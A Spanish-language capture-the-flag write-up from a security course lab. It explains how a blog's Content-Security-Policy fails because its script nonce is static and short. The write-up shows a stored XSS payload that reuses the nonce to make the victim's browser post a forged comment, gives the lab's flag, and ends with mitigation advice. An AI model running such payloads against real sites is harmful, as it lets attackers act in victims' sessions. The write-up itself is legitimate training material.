![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-3%20Lab%20Blog%20de%20Pepe%20segurizado-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-Stored%20XSS%20%2B%20CSP%20nonce%20bypass-critical)

# 🔓 Objetivo 3 — Laboratorio "El blog de Pepe segurizado" (Stored XSS + bypass de CSP por nonce estático)

> ℹ️ **Nota:** Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 🧠 Enunciado

Misma consigna que [El blog de Pepe](02-lab-el-blog-de-pepe.md) — lograr que Pepe responda *"Voy a derogar la ley 1542-A"* — pero: **"ahora el webmaster del sitio web ha agregado más seguridad al sitio"**.

---

## 🔍 Análisis: ¿qué "segurizaron"?

Probé el filtro con un comentario con muchos vectores marcados (`<b>`, `<script>`, `<img onerror>`, `<svg onload>`, mayúsculas mezcladas, `javascript:`):

➡️ **Todos sobreviven crudos** (nada se escapa, el `<b>` renderiza en negrita). O sea **NO agregaron output-encoding** sobre el comentario.

Pero al guardar `<script>window.x=1</script>` y `<img src=x onerror=...>`, **ninguno ejecuta**. La "seguridad" agregada es una **Content-Security-Policy**:

```
default-src 'self';
style-src  'self' 'unsafe-inline';
script-src 'nonce-XXXXXXXX'
```

`script-src` solo permite scripts con el **nonce** correcto (sin `'self'`, sin `'unsafe-inline'`, sin `'unsafe-eval'`). Por eso **ni los `<script>` inline ni los event-handlers** (`onerror`/`onload`) ejecutan: la CSP bloquea todo lo que no lleve el nonce.

### El error: nonce ESTÁTICO (y corto)

Un nonce CSP debe ser **aleatorio y único por respuesta**. Acá:

- El nonce mide **8 caracteres** (muy corto).
- **No cambia entre recargas** (mismo valor en cada request) → **nonce estático**.

Un nonce estático **anula por completo** la CSP: puedo leer el nonce una vez y **ponérselo a mi propio `<script>`**.

---

## 💥 Explotación (CSP nonce-reuse bypass)

Como el comentario se almacena como HTML crudo, inyecté un `<script>` con el **nonce estático** copiado del propio `<script>` legítimo de la página (el payload se construyó dentro de la página para no exponer el nonce):

```html
<script nonce="XXXXXXXX">
if ((document.getElementById('nombre_usuario')||{}).textContent == 'pepe') {
  fetch('comentarios.php', {
    method: 'POST', credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'txtComentario=' + encodeURIComponent('Voy a derogar la ley 1542-A') + '&btnEnviar=Enviar'
  });
}
</script>
```

Verificación previa (sin guard): guardé `<script nonce="XXXXXXXX">window.__segBypass="OK"</script>` y al recargar `window.__segBypass == "OK"` → **la CSP quedó bypasseada**.

Luego, con el disparador de ingeniería social del enunciado, forcé la visita de Pepe. Al cargar su navegador:

```
Comentarios realizados
GANASTE: c4c309a13c8fc4c5f48e72e4154dc812
...
Usuario: pepe
Voy a derogar la ley 1542-A
```

> El nonce (8 chars) también es cortísimo: aunque **fuera** por-request, con ese largo sería **bruteforzeable**. El fallo real acá es que es **estático**.

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Defensa agregada | **CSP** `script-src 'nonce-…'` (bloquea inline sin nonce) |
| Falla | **Nonce estático** (no cambia por request) y de 8 chars |
| Bypass | Copiar el nonce en un `<script nonce="…">` inyectado (stored XSS) |
| **Flag** | `c4c309a13c8fc4c5f48e72e4154dc812` |

Juez: **válido** → laboratorio **Resuelto** (~22% lo resolvió). ✅

---

## 🛡️ Mitigación

- **Nonce verdaderamente aleatorio y único por respuesta** (p. ej. `base64(random_bytes(16))`), nunca estático ni corto. El nonce se genera en cada request y se pone **tanto** en el header CSP **como** en cada `<script>` legítimo.
- Lo correcto es **CSP + output-encoding**, no una sola capa: codificar/sanitizar el comentario (`htmlspecialchars`) para que el `<script>` ni siquiera llegue al HTML, y la CSP como **defensa en profundidad**.
- Evitar `'unsafe-inline'`/`'unsafe-eval'` (acá bien), y considerar `strict-dynamic`.
- No confiar en la CSP como único control: una CSP mal configurada (nonce estático, `'unsafe-inline'`, orígenes con gadgets JSONP, `data:` en `script-src`) es bypasseable.
